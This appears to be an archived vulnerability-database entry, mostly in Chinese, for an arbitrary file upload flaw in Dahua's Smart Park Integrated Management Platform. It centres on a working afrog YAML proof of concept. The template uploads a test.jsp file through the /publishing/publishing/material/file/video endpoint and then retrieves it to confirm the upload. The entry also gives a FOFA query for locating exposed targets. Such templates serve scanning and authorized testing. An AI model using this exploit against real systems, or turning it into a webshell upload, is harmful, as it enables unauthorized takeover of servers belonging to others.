---
title: 'dahua-zhyq-video-fileupload: 大华 智慧园区综合管理平台 video 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-video-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/PzMToqfpgMSJiLAyyNSPN76AJwjOitmGo7hi0D4D_IQ_A9r1xbttNoWQy_kvyUKNQt0h8o1ZwU9_IAIBqgmTqfJJuVKqnT-ex0sKEbE3EUbHjQlQgm6E9scGjw7pu-qSj1CDs94Lxz9cxmi7umvCoGOxJ2J-JSZmWs1QDQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-video-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664075.html
- https://blog.csdn.net/2201_75756681/article/details/135362302
- https://stack.chaitin.com/vuldb/detail/d6279c89-3377-475d-b19b-ae75ca63e702
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2430509
- https://blog.csdn.net/weixin_44304678/article/details/143220549
---

# dahua-zhyq-video-fileupload: 大华 智慧园区综合管理平台 video 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PzMToqfpgMSJiLAyyNSPN76AJwjOitmGo7hi0D4D_IQ_A9r1xbttNoWQy_kvyUKNQt0h8o1ZwU9_IAIBqgmTqfJJuVKqnT-ex0sKEbE3EUbHjQlQgm6E9scGjw7pu-qSj1CDs94Lxz9cxmi7umvCoGOxJ2J-JSZmWs1QDQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华 智慧园区综合管理平台 video 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器中，控制服务器权限fofa: app="dahua-智慧园区综合管理平台"

## PoC

```yaml
id: dahua-zhyq-video-fileupload

info:
  name: 大华 智慧园区综合管理平台 video 任意文件上传漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    大华 智慧园区综合管理平台 video 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器中，控制服务器权限
    fofa: app="dahua-智慧园区综合管理平台"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/大华/大华%20智慧园区综合管理平台%20video%20任意文件上传漏洞.html
  tags: dahua,fileupload
  created: 2023/08/13

set:
  randstr: randomLowercase(10)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /publishing/publishing/material/file/video
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"Filedata\"; filename=\"test.jsp\"\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"Submit\"\r\n\
        \r\n\
        submit\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200  && response.body.bcontains(b'"path":')
    output:
      search: '"\"path\":\"(?P<path>.*?)\"".bsubmatch(response.body)'
      path: search["path"]
  r1:
    request:
      method: GET
      path: /publishingImg/{{path}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dahua-zhyq-video-fileupload-大华-智慧园区综合管理平台-video-任意文件上传漏洞.yaml`](../../pocs/2025/2025_dahua-zhyq-video-fileupload-大华-智慧园区综合管理平台-video-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhyq-video-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%A4%A7%E5%8D%8E-%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-video-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664075.html
- https://blog.csdn.net/2201_75756681/article/details/135362302
- https://stack.chaitin.com/vuldb/detail/d6279c89-3377-475d-b19b-ae75ca63e702
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2430509
- https://blog.csdn.net/weixin_44304678/article/details/143220549
